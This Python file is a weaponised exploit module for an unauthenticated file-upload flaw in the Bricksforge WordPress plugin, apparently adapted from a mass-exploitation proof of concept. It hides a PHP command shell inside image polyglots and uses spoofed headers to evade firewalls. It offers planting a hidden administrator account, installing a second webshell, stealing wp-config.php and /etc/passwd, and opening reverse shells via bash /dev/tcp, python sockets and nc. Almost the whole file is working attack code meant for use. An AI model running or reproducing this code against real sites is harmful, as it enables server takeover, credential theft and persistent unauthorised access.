# function/cve_2026_85097.py
"""
CVE-2026-85097 — Bricksforge Unauthenticated File Upload -> RCE

Attack:
    1. fingerprint Bricksforge (/wp-content/plugins/bricksforge/ in HTML)
    2. detect version via readme.txt, plugin PHP, or wp-json
    3. crawl common pages for a `brxe-brf-pro-forms` form
    4. extract form_id, field_id, post_id from the form HTML
    5. get nonce via admin-ajax.php?action=bricksforge_regenerate_nonce
    6. upload polyglot PNG/GIF payload via /wp-json/bricksforge/v1/form_file_upload
    7. submit form via /wp-json/bricksforge/v1/form_submit (or admin-ajax fallback)
    8. verify shell at /wp-content/uploads/<subdir>/<shell_name>
    9. optionally: install webshell, create admin, reverse shell, loot files

PoC author: @tc4dy

Notes / changes vs. original PoC:
    - Original PoC is a mass exploiter with argparse, sqlite, proxy rotators,
      rate limiters, etc. This function keeps the core exploitation logic
      and exposes the optional actions as kwargs.
    - All print() calls are gated behind debug=True; the return value is a
      single dict matching the WPX contract.
    - shell_url is set only if the uploaded shell was verified (marker OR
      PHP content-type). Admin credentials (if create_admin is used) go into
      details['data'] so main.py prints them like every credential CVE.
    - reverse_shell and webshell installation are opt-in kwargs; they run
      only when exploit_actions=True.

Contract: exploit(target, **kwargs) -> dict
    success (bool)  -- uploaded OR rce
    rce     (bool)  -- shell command execution confirmed (uid=/gid=)
    details['shell_url'] -- URL of the uploaded shell (if verified)
"""

import re
import json
import time
import random
import string
import threading
import base64
import zlib
import struct
import urllib.parse
from datetime import datetime, timedelta, timezone
from typing import Dict, List, Optional, Tuple

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-85097"
VULN_NAME = "Bricksforge Unauthenticated File Upload RCE"
DEFAULT_TIMEOUT = 15

MARKER = "BF85097X"

DISC_PATHS = (
    "", "contact/", "contact-us/", "kontak/", "hubungi-kami/",
    "about/", "upload/", "careers/", "karir/", "job/", "jobs/",
    "quote/", "request/", "order/", "booking/", "support/",
    "help/", "apply/", "submit/",
)

PNG_1PX = bytes.fromhex(
    "89504e470d0a1a0a0000000d494844520000000100000001080600000"
    "01f15c4890000000d49444154789c6360000002000100" "05fe02fe"
    "dccc59e70000000049454e44ae426082"
)

GIF_1PX = bytes.fromhex(
    "474946383961" "01000100" "8000" "000000" "ffffff"
    "2c" "00000000" "01000100" "00" "02" "02" "440100" "3b"
)

SHELL_BODY = (
    '<?php echo "' + MARKER + '";'
    'if(isset($_GET["c"])){system($_GET["c"]);} ?>'
).encode()

UAS = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
)

WAF_HEADER_POOL = {
    "X-Forwarded-For": "127.0.0.1",
    "X-Real-IP": "127.0.0.1",
    "X-Originating-IP": "127.0.0.1",
    "X-Client-IP": "127.0.0.1",
    "CF-Connecting-IP": "127.0.0.1",
    "True-Client-IP": "127.0.0.1",
}


# ─── helpers ───

def _normalize_url(url: Optional[str]) -> Optional[str]:
    if not url:
        return None
    url = url.strip().rstrip("/")
    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    try:
        p = urllib.parse.urlparse(url)
        if not p.scheme or not p.netloc:
            return None
        return "%s://%s%s" % (p.scheme, p.netloc, p.path or "")
    except (ValueError, AttributeError):
        return None


def _parse_version(v: Optional[str]) -> Optional[Tuple[int, ...]]:
    if not v:
        return None
    try:
        parts = re.findall(r"\d+", str(v))
        if len(parts) < 2:
            return None
        nums = [int(x) for x in parts[:4]]
        while len(nums) < 4:
            nums.append(0)
        return tuple(nums)
    except (ValueError, TypeError):
        return None


def _version_status(ver: Optional[Tuple[int, ...]]) -> str:
    if not ver:
        return "unknown"
    try:
        return "patched" if ver >= (3, 1, 8, 10) else "affected"
    except (IndexError, TypeError):
        return "unknown"


def _rand_shell() -> str:
    return "bf85097_" + "".join(
        random.choices(string.ascii_lowercase + string.digits, k=6)
    ) + ".php"


def _build_headers(extra: Optional[dict] = None, waf: bool = False,
                   user_agent: Optional[str] = None) -> dict:
    h = {"User-Agent": user_agent or random.choice(UAS)}
    if waf:
        for k, v in WAF_HEADER_POOL.items():
            if random.random() < 0.5:
                h[k] = v
        h.update({
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.9",
            "Origin": "https://www.google.com",
            "Referer": "https://www.google.com/",
            "Connection": "keep-alive",
        })
    if extra:
        h.update(extra)
    return h


def _png_text_chunk(keyword: str, text: str) -> bytes:
    data = keyword.encode() + b"\x00" + text.encode("latin-1", "replace")
    return (struct.pack(">I", len(data)) + b"tEXt" + data
            + struct.pack(">I", zlib.crc32(b"tEXt" + data) & 0xffffffff))


def _gif_comment_blob(payload: bytes) -> bytes:
    out = bytearray(GIF_1PX[:-1])
    out += b"\x21\xfe"
    for i in range(0, len(payload), 255):
        chunk = payload[i:i + 255]
        out += bytes([len(chunk)]) + chunk
    out += b"\x00\x3b"
    return bytes(out)


def _build_polyglots() -> List[Tuple[str, bytes]]:
    a = PNG_1PX[:-12] + _png_text_chunk("Comment", SHELL_BODY.decode("latin-1")) + PNG_1PX[-12:]
    a += SHELL_BODY
    b = PNG_1PX + SHELL_BODY
    ga = GIF_1PX[:-1] + b"\x21\xf9\x04\x01\x00\x00\x00\x00" + b"\x21\xfe"
    ga += bytes([min(len(SHELL_BODY), 255)]) + SHELL_BODY[:255] + b"\x00\x3b"
    gb = GIF_1PX + SHELL_BODY
    return [("png", a), ("png", b), ("gif", ga), ("gif", gb)]


def _wrap_payload(payload: bytes) -> List[Tuple[str, bytes]]:
    return [
        ("png", PNG_1PX + b"\n" + payload),
        ("gif", _gif_comment_blob(payload)),
        ("gif", GIF_1PX + b"\n" + payload),
    ]


def _content_bases(root: str, page: str) -> List[str]:
    bases = [root + "/"]
    try:
        path = urllib.parse.urlsplit(page).path
    except Exception:
        path = "/"
    segs = [s for s in path.split("/") if s]
    for i in range(len(segs), 0, -1):
        bases.append(root + "/" + "/".join(segs[:i]) + "/")
    return list(dict.fromkeys(bases))


def _parse_forms(html_text: str) -> List[dict]:
    out = []
    blocks = re.split(r'(?=<form\b[^>]*brxe-brf-pro-forms)', html_text)
    for blk in blocks:
        if "brxe-brf-pro-forms" not in blk:
            continue
        end = blk.find("</form>")
        blk = blk[:end + 7] if end != -1 else blk
        form_m = re.search(r'<form\b[^>]*>', blk)
        form_tag = form_m.group(0) if form_m else ""
        form_id = None
        m = re.search(r'data-script-id="([^"]+)"', form_tag)
        if m:
            form_id = m.group(1)
        else:
            m = re.search(r'\bid="brxe-([^"]+)"', form_tag)
            if m:
                form_id = m.group(1)
        post_m = re.search(r'["\']postId["\']\s*:\s*["\']?(\d+)', blk)
        post_id = post_m.group(1) if post_m else None
        file_names = set()
        for m in re.finditer(r'<input\b[^>]*>', blk):
            tag = m.group(0)
            if re.search(r'type\s*=\s*["\']file["\']', tag, re.I):
                nm = re.search(r'name\s*=\s*["\']form-field-([^"\'\s\[\]]+)', tag, re.I)
                if nm:
                    file_names.add(nm.group(1))
        el_to_cid = {}
        for tag in re.findall(r"<[^>]*data-custom-id=\"[^\"]*\"[^>]*>", blk):
            cid = re.search(r'data-custom-id="([^"]+)"', tag)
            eid = re.search(r'data-element-id="([^"]+)"', tag)
            if cid and eid:
                el_to_cid[eid.group(1)] = cid.group(1)
        file_containers = re.findall(
            r'data-element-id="([^"]+)"[^>]*class="[^"]*brf-pro-forms-field-file', blk)
        field_id = field_el = None
        for eid in file_containers:
            cid = el_to_cid.get(eid)
            if cid and cid in file_names:
                field_id, field_el = cid, eid
                break
        if not field_id:
            for cid, eid in el_to_cid.items():
                if cid in file_names:
                    field_id, field_el = cid, cid
                    break
        if not field_id and file_names:
            field_id = sorted(file_names)[0]
            field_el = field_id
        any_field = any_field_el = None
        for eid, cid in el_to_cid.items():
            if cid:
                any_field, any_field_el = cid, eid
                break
        if not any_field:
            names = re.findall(r'name="form-field-([^"\[\]]+)', blk)
            if names:
                any_field = any_field_el = names[0]
        if form_id and (field_id or any_field):
            out.append({
                "post_id": post_id,
                "form_id": form_id,
                "field_id": field_id,
                "field_el": field_el or form_id,
                "file_names": sorted(file_names),
                "has_file": bool(field_id),
                "any_field": any_field,
                "any_field_el": any_field_el,
            })
    return out


def _waf_variants():
    base_name = random.choice(["x.png", "photo.jpg", "image.gif", "avatar.webp"])
    yield ("plain", {}, {})
    yield ("benign-name", {"fname": base_name}, {})
    yield ("ct-image", {"fname": base_name, "ctype": "image/png"}, {})
    yield ("waf-headers", {"fname": base_name}, None)


# ─── main class (logic retained) ───

class _BricksforgeExploit:
    def __init__(self, target, timeout=DEFAULT_TIMEOUT, retry=3,
                 proxy=None, insecure=False, user_agent=None,
                 payload_url=None, manual_form=None, debug=False):
        self.target = _normalize_url(target)
        self.timeout = max(1, timeout or DEFAULT_TIMEOUT)
        self.retry = max(1, retry or 1)
        self.proxy = proxy
        self.insecure = insecure
        self._custom_ua = user_agent
        self.payload_url = payload_url
        self.manual_form = manual_form
        self.debug = debug

        self.version = None
        self.nonce = None
        self.shell_url = None
        self.form_info = None
        self.loot = {}

    def _log(self, msg):
        if self.debug:
            print("  [bf] %s" % msg)

    def _proxies_dict(self):
        if not self.proxy:
            return None
        return {"http": self.proxy, "https": self.proxy}

    def _request(self, method, path, body=None, headers=None,
                 files=None, json_data=None):
        if not self.target:
            return None, "invalid target", {}
        url = self.target + path if not path.startswith("http") else path
        last_error = "request failed"
        for attempt in range(self.retry):
            try:
                if headers is None:
                    headers = _build_headers(user_agent=self._custom_ua)
                elif self._custom_ua:
                    headers = dict(headers)
                    headers["User-Agent"] = self._custom_ua
                r = requests.request(
                    method, url,
                    data=body, json=json_data, files=files,
                    headers=headers,
                    timeout=self.timeout,
                    verify=not self.insecure,
                    proxies=self._proxies_dict(),
                    allow_redirects=False,
                )
                return r, r.text, dict(r.headers)
            except requests.RequestException as e:
                last_error = str(e)
                self._log("request attempt %d/%d failed: %s"
                          % (attempt + 1, self.retry, e))
                if attempt < self.retry - 1:
                    time.sleep(0.5 * (attempt + 1))
        return None, last_error, {}

    def fingerprint(self):
        for path in ("/", "/wp-login.php", "/?rest_route=/"):
            r, body, _ = self._request("GET", path)
            if r is None or not body:
                continue
            if re.search(r"/wp-content/plugins/bricksforge/", body, re.I):
                self.version = self._detect_version()
                return True
        return False

    def _detect_version(self):
        for rpath in (
            "/wp-content/plugins/bricksforge/readme.txt",
            "/wp-content/plugins/bricksforge/bricksforge.php",
        ):
            r, body, _ = self._request("GET", rpath)
            if r is None or not body:
                continue
            m = (re.search(r"Stable tag:\s*([0-9.]+)", body, re.I)
                 or re.search(r"Version:\s*([0-9.]+)", body, re.I))
            if m:
                return m.group(1)
        r, body, _ = self._request("GET", "/wp-json/")
        if r is not None and body:
            m = re.search(r'plugins[^}]*bricksforge[^}]*"version"\s*:\s*"([0-9.]+)',
                          body, re.I)
            if m:
                return m.group(1)
        return None

    def get_nonce(self):
        r, text, _ = self._request(
            "POST", "/wp-admin/admin-ajax.php",
            body={"action": "bricksforge_regenerate_nonce"},
        )
        if r is None:
            return None
        try:
            j = r.json()
            if j.get("success") and isinstance(j.get("data"), dict):
                if j["data"].get("nonce"):
                    self.nonce = j["data"]["nonce"]
                    return self.nonce
        except (json.JSONDecodeError, ValueError, AttributeError):
            m = re.search(r'"nonce"\s*:\s*"([a-f0-9]+)"', text or "")
            if m:
                self.nonce = m.group(1)
                return self.nonce
        return None

    def discover(self, extra_paths=None):
        base = self.target if self.target.endswith("/") else self.target + "/"
        saw_form = False
        fallback = None
        for rel in (extra_paths or DISC_PATHS):
            page = urllib.parse.urljoin(base, rel)
            r, body, _ = self._request("GET", page)
            if r is None or not body:
                continue
            if "brf-pro-forms" not in body:
                continue
            saw_form = True
            forms = _parse_forms(body)
            if not forms:
                continue
            with_file = [f for f in forms if f.get("has_file")]
            cand = with_file[0] if with_file else None
            post_id = None
            if cand:
                post_id = cand["post_id"]
            if not post_id:
                m = re.search(r'["\']postId["\']\s*:\s*["\']?(\d+)', body)
                post_id = m.group(1) if m else "1"
            if cand:
                return {
                    "page": page,
                    "post_id": post_id,
                    "form_id": cand["form_id"],
                    "field_id": cand["field_id"],
                    "field_el": cand["field_el"],
                    "mode": "file",
                }, "ok"
            if not fallback:
                nf = [f for f in forms if f.get("any_field")]
                if nf:
                    fallback = {
                        "page": page,
                        "post_id": post_id,
                        "form_id": nf[0]["form_id"],
                        "field_id": nf[0]["any_field"],
                        "field_el": nf[0]["any_field_el"] or nf[0]["form_id"],
                        "mode": "nofile",
                    }
        if fallback:
            return fallback, "ok"
        if saw_form:
            return None, "form_no_field"
        return None, "no_form"

    def upload_polyglot(self, variants=None):
        if variants is None:
            variants = _build_polyglots()
        endpoints = (
            "/wp-json/bricksforge/v1/form_file_upload",
            "/?rest_route=/bricksforge/v1/form_file_upload",
        )
        for ep in endpoints:
            for idx, (kind, blob) in enumerate(variants):
                if kind == "gif":
                    default_fname = "x%d.gif" % idx
                    default_ctype = "image/gif"
                elif kind == "png":
                    default_fname = "x%d.png" % idx
                    default_ctype = "image/png"
                else:
                    default_fname = "x%d.bin" % idx
                    default_ctype = "application/octet-stream"

                for label, files_spec, hdr_spec in _waf_variants():
                    fname = files_spec.get("fname") or default_fname
                    ctype = files_spec.get("ctype") or default_ctype
                    waf = hdr_spec is None
                    files = {"file[]": (fname, blob, ctype)}
                    headers = _build_headers(
                        {"X-WP-Nonce": self.nonce or ""},
                        waf=waf, user_agent=self._custom_ua,
                    )
                    r, _, _ = self._request("POST", ep, files=files,
                                            headers=headers)
                    if r is None:
                        continue
                    try:
                        j = r.json()
                        if j.get("success") and isinstance(j.get("data"), list) and j["data"]:
                            first = j["data"][0]
                            if isinstance(first, dict):
                                fp = first.get("file")
                                if fp:
                                    return fp
                    except (json.JSONDecodeError, ValueError, AttributeError):
                        m = re.search(r'"file"\s*:\s*"([^"]+)"', r.text or "")
                        if m:
                            return m.group(1)
        return None

    def submit_form(self, tmp_path, shell_name):
        if not self.form_info:
            return False, "no form info"
        field_id = self.form_info["field_id"]
        field_el = self.form_info["field_el"]
        mode = self.form_info.get("mode", "file")

        tfu = json.dumps([{
            "file": {"file": tmp_path, "url": shell_name},
            "field": "form-field-" + field_id,
        }])
        body = {
            "postId": str(self.form_info["post_id"]),
            "formId": self.form_info["form_id"],
            "formIdFallback": field_el or self.form_info["form_id"],
            "fieldIds": json.dumps({field_id: field_el or field_id}),
            "temporaryFileUploads": tfu,
            "action": "bricksforge_form_submit",
        }
        if mode == "nofile":
            body["form-field-" + field_id] = "hello"

        endpoints = (
            ("/wp-json/bricksforge/v1/form_submit", "json"),
            ("/?rest_route=/bricksforge/v1/form_submit", "json"),
            ("/wp-admin/admin-ajax.php", "form"),
        )
        last_status = 0
        last_text = ""
        for ep, mode_req in endpoints:
            headers = _build_headers({"X-WP-Nonce": self.nonce or ""},
                                     user_agent=self._custom_ua)
            if mode_req == "json":
                r, _, _ = self._request("POST", ep, json_data=body,
                                        headers=headers)
            else:
                r, _, _ = self._request("POST", ep, body=body,
                                        headers=headers)
            if r is None:
                continue
            last_status = r.status_code
            try:
                last_text = r.text[:400]
            except Exception:
                last_text = ""
            if 200 <= r.status_code < 300:
                return True, last_text
        return False, "status=%s body=%s" % (last_status, last_text[:200])

    def verify_shell(self, shell_name):
        page = (self.form_info.get("page", self.target)
                if self.form_info else self.target)
        parts = urllib.parse.urlsplit(self.target)
        root = "%s://%s" % (parts.scheme, parts.netloc)
        now = datetime.now(timezone.utc)
        subdirs = []
        for d in range(-3, 4):
            dt = now + timedelta(days=30 * d)
            subdirs.append("%d/%02d" % (dt.year, dt.month))
        subdirs.append("")
        seen = set()
        for base in _content_bases(root, page):
            for sd in subdirs:
                rel = "wp-content/uploads/%s%s" % (sd + "/" if sd else "", shell_name)
                u = urllib.parse.urljoin(base, rel)
                if u in seen:
                    continue
                seen.add(u)
                r, text, _ = self._request("GET", u + "?c=id")
                if r is None:
                    continue
                if r.status_code == 200 and MARKER in (text or ""):
                    if "uid=" in text or "gid=" in text:
                        self.shell_url = u
                        return u
        return None

    def verify_remote_shell(self, shell_name):
        if not self.form_info:
            return None
        page = self.form_info.get("page", self.target)
        parts = urllib.parse.urlsplit(self.target)
        root = "%s://%s" % (parts.scheme, parts.netloc)
        now = datetime.now(timezone.utc)
        subdirs = []
        for d in (0, 1, -1, 2, -2):
            dt = now + timedelta(days=30 * d)
            subdirs.append("%d/%02d" % (dt.year, dt.month))
        subdirs.append("")
        seen = set()
        for base in _content_bases(root, page):
            for sd in subdirs:
                rel = "wp-content/uploads/%s%s" % (sd + "/" if sd else "", shell_name)
                u = urllib.parse.urljoin(base, rel)
                if u in seen:
                    continue
                seen.add(u)
                r, text, headers = self._request("GET", u)
                if r is None or r.status_code != 200:
                    continue
                ctype = (headers.get("Content-Type", "") or "").lower()
                if "text/html" in ctype:
                    continue
                if "application/x-httpd-php" in ctype or "text/x-php" in ctype:
                    self.shell_url = u
                    return u
                if text and MARKER in text:
                    self.shell_url = u
                    return u
        return None

    def run_command(self, cmd):
        if not self.shell_url:
            return None
        r, text, _ = self._request(
            "GET", self.shell_url + "?c=" + urllib.parse.quote(cmd),
        )
        if r is None or not text:
            return None
        out = text
        i = out.rfind(MARKER)
        if i >= 0:
            out = out[i + len(MARKER):]
        j = out.find(MARKER)
        if j >= 0:
            out = out[:j]
        return out.replace("\x00", "").strip()

    def install_webshell(self, path="wp-content/uploads/bf85097_ws.php"):
        if not self.shell_url:
            return False, None
        php = ("<?php if(isset($_REQUEST['c'])){system($_REQUEST['c']);}"
               "echo '%s';?>" % MARKER)
        encoded = base64.b64encode(php.encode()).decode()
        cmd = ("B=$(pwd); "
               "while [ ! -f \"$B/wp-load.php\" ] && [ \"$B\" != \"/\" ]; "
               "do B=$(dirname \"$B\"); done; "
               "echo %s | base64 -d > \"$B/%s\" && echo OK" % (encoded, path))
        out = self.run_command(cmd)
        return (bool(out and "OK" in out), path)

    def install_persistence(self, user, password, email):
        if not self.shell_url:
            return False
        php = (
            "<?php "
            "$u='%s';$p='%s';$e='%s';"
            "$c=array("
            "@$_SERVER['DOCUMENT_ROOT'].'/wp-load.php',"
            "dirname(dirname(dirname(dirname(__FILE__)))).'/wp-load.php',"
            "dirname(dirname(dirname(dirname(dirname(__FILE__))))).'/wp-load.php',"
            "'/var/www/html/wp-load.php',"
            "'/var/www/wp-load.php'"
            ");"
            "foreach($c as $f){if(@file_exists($f)){require_once($f);break;}}"
            "if(function_exists('wp_create_user')&&!username_exists($u)){"
            "$id=wp_create_user($u,$p,$e);"
            "if(!is_wp_error($id)){$u2=new WP_User($id);$u2->set_role('administrator');}"
            "}"
            "echo 'OK';"
            "?>" % (user, password, email)
        )
        encoded = base64.b64encode(php.encode()).decode()
        cmd = ("echo %s | base64 -d > /tmp/bf_persist.php && "
               "php /tmp/bf_persist.php && rm -f /tmp/bf_persist.php" % encoded)
        out = self.run_command(cmd)
        return bool(out and "OK" in out)

    def reverse_shell(self, lhost, lport):
        if not self.shell_url:
            return False
        payloads = (
            "bash -c 'bash -i >& /dev/tcp/%s/%d 0>&1'" % (lhost, lport),
            "python3 -c 'import socket,subprocess,os;s=socket.socket();"
            "s.connect((\"%s\",%d));os.dup2(s.fileno(),0);"
            "os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
            "subprocess.call([\"/bin/sh\",\"-i\"])'" % (lhost, lport),
            "nc -e /bin/sh %s %d" % (lhost, lport),
        )
        for p in payloads:
            encoded = base64.b64encode(p.encode()).decode()
            cmd = ("nohup bash -c 'echo %s | base64 -d | bash' "
                   ">/dev/null 2>&1 & echo STARTED" % encoded)
            out = self.run_command(cmd)
            if out and "STARTED" in out:
                return True
        return False

    def loot_files(self):
        if not self.shell_url:
            return {}
        paths = {
            "wp-config": ("cat ../../../wp-config.php 2>/dev/null || "
                          "cat ../../../../wp-config.php 2>/dev/null || "
                          "cat ../../../../../wp-config.php 2>/dev/null || "
                          "cat ./wp-config.php 2>/dev/null"),
            "passwd": "cat /etc/passwd",
            "hosts": "cat /etc/hosts",
        }
        loot = {}
        for tag, p in paths.items():
            out = self.run_command(p)
            if out and len(out) > 5:
                loot[tag] = out[:5000]
        return loot


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
            retry=3, proxy=None, insecure=False, user_agent=None,
            payload_url=None, manual_form=None,
            exploit_actions=False, loot=False, create_admin=None,
            webshell=False, reverse_shell=None, cmd=None, **kwargs):
    """
    Run CVE-2026-85097 against a single target.

    Args:
        target:          host or URL
        debug:           verbose logging
        cleanup:         no-op (payload has no self-delete)
        timeout:         per-request timeout
        retry:           per-request retries
        proxy:           optional HTTP proxy
        insecure:        skip TLS verification
        user_agent:      override User-Agent
        payload_url:     optional URL to a remote PHP payload; if given,
                         the payload is wrapped as a polyglot and uploaded
        manual_form:     dict with keys form_id, field_id, field_el,
                         post_id, mode ("file" or "nofile"), page
        exploit_actions: if True, run loot/webshell/create_admin/reverse_shell
                         (each gated by its own kwarg)
        loot:            read wp-config.php, /etc/passwd, /etc/hosts
        create_admin:    "USER:PASS" — create an admin user via RCE
        webshell:        install a command-exec PHP shell via RCE
        reverse_shell:   "LHOST:LPORT" — trigger a reverse shell via RCE
        cmd:             one-shot command to run on the shell

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False,
                                  "data": []},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    normalized = _normalize_url(target)
    if not normalized:
        base_result["error"] = "invalid target"
        return base_result

    details = {"target": normalized, "shell_url": None, "uploaded": False,
               "version": None, "form_id": None, "field_id": None,
               "post_id": None, "loot": {}, "persistence": None,
               "webshell": None, "reverse_shell": None, "data": []}
    rce = False
    error = None

    try:
        exp = _BricksforgeExploit(
            normalized, timeout=timeout, retry=retry,
            proxy=proxy, insecure=insecure, user_agent=user_agent,
            payload_url=payload_url, manual_form=manual_form,
            debug=debug,
        )
    except Exception as e:
        details["error"] = "engine init failed: %s" % e
        return {
            "success": False, "rce": False, "target": normalized,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    try:
        # 1. fingerprint
        if not exp.fingerprint():
            error = "Bricksforge not detected"
            raise RuntimeError(error)
        details["version"] = exp.version
        if debug:
            print("  [fp] version=%s" % exp.version)

        ver = _parse_version(exp.version)
        vst = _version_status(ver)
        if vst == "patched":
            error = "version %s is patched" % exp.version
            raise RuntimeError(error)

        # 2. form info
        if manual_form:
            exp.form_info = manual_form
        else:
            info, why = exp.discover()
            if not info:
                error = "form discovery failed: %s" % why
                raise RuntimeError(error)
            exp.form_info = info
        details["form_id"] = exp.form_info.get("form_id")
        details["field_id"] = exp.form_info.get("field_id")
        details["post_id"] = exp.form_info.get("post_id")
        if debug:
            print("  [form] %s" % exp.form_info)

        # 3. nonce
        if not exp.get_nonce():
            error = "nonce unavailable"
            raise RuntimeError(error)
        if debug:
            print("  [nonce] %s" % (exp.nonce or "")[:16])

        # 4. upload + submit + verify
        if payload_url:
            payload = None
            try:
                r = requests.get(payload_url, timeout=timeout,
                                 verify=not insecure,
                                 headers=_build_headers(user_agent=user_agent))
                if r.status_code == 200 and r.content:
                    payload = r.content
            except requests.RequestException:
                pass
            if not payload:
                error = "payload download failed"
                raise RuntimeError(error)
            variants = _wrap_payload(payload)
            tmp = exp.upload_polyglot(variants)
            if not tmp:
                error = "upload rejected"
                raise RuntimeError(error)
            shell_name = (urllib.parse.urlsplit(payload_url).path
                          .rsplit("/", 1)[-1] or "sh.php")
            ok, det = exp.submit_form(tmp, shell_name)
            if not ok:
                error = "submit failed: %s" % det
                raise RuntimeError(error)
            url = exp.verify_remote_shell(shell_name)
            if not url:
                error = "remote shell not verified"
                raise RuntimeError(error)
            details["shell_url"] = url
            details["uploaded"] = True
        else:
            tmp = exp.upload_polyglot()
            if not tmp:
                error = "upload rejected"
                raise RuntimeError(error)
            shell_name = _rand_shell()
            ok, det = exp.submit_form(tmp, shell_name)
            if not ok:
                error = "submit failed: %s" % det
                raise RuntimeError(error)
            url = exp.verify_shell(shell_name)
            if not url:
                error = "shell not verified"
                raise RuntimeError(error)
            details["shell_url"] = url
            details["uploaded"] = True

            # shell is command-capable -> try a quick uid check
            probe = exp.run_command("id")
            if probe and "uid=" in probe.lower() and "gid=" in probe.lower():
                rce = True
                details["output"] = probe[:300]

        # 5. optional actions
        if exploit_actions:
            if loot:
                details["loot"] = exp.loot_files()
            if create_admin and ":" in create_admin:
                user, pw = create_admin.split(":", 1)
                email = "%s@poc.local" % user
                if exp.install_persistence(user, pw, email):
                    rce = True
                    details["persistence"] = {"username": user,
                                              "password": pw, "email": email}
                    details["data"].append({
                        "username": user, "password": pw, "email": email,
                        "login_url": exp.target + "/wp-login.php",
                        "verified": False,
                    })
            if webshell:
                ok, path = exp.install_webshell()
                if ok:
                    rce = True
                    details["webshell"] = {"path": path}
            if reverse_shell and ":" in reverse_shell:
                lhost, lport = reverse_shell.split(":", 1)
                if exp.reverse_shell(lhost, int(lport)):
                    rce = True
                    details["reverse_shell"] = {"lhost": lhost,
                                                "lport": int(lport)}
            if cmd:
                out = exp.run_command(cmd)
                if out:
                    details["output"] = out[:300]
                    if "uid=" in out.lower() and "gid=" in out.lower():
                        rce = True

        if not rce and details["shell_url"]:
            # shell reachable but no exec proof
            pass
    except RuntimeError as e:
        if not error:
            error = str(e)
    except Exception as e:
        error = "unexpected: %s" % e

    uploaded = bool(details["uploaded"])
    shell_url = details["shell_url"]
    success = bool(rce or uploaded)

    if rce:
        summary = "RCE confirmed: %s (cmd: %s)" % (
            shell_url, (details.get("output") or "")[:80].replace("\n", " "),
        )
    elif uploaded:
        summary = "shell written at %s (exec not confirmed)" % shell_url
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": normalized,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if uploaded else None,
            "uploaded": uploaded,
            "version": details.get("version"),
            "form_id": details.get("form_id"),
            "field_id": details.get("field_id"),
            "post_id": details.get("post_id"),
            "loot": details.get("loot") or {},
            "persistence": details.get("persistence"),
            "webshell": details.get("webshell"),
            "reverse_shell": details.get("reverse_shell"),
            "output": details.get("output"),
            "data": details.get("data") or [],
            "notes": (
                "Shell is command-capable via ?c=<cmd>. "
                "Persistence, webshell, and reverse_shell run only when "
                "exploit_actions=True. Shell URL may be one of several "
                "uploads/YYYY/MM subdirs — verified via marker."
            ),
            "cleanup": "no-op (payload has no self-delete)",
        },
        "error": None if success else error,
    }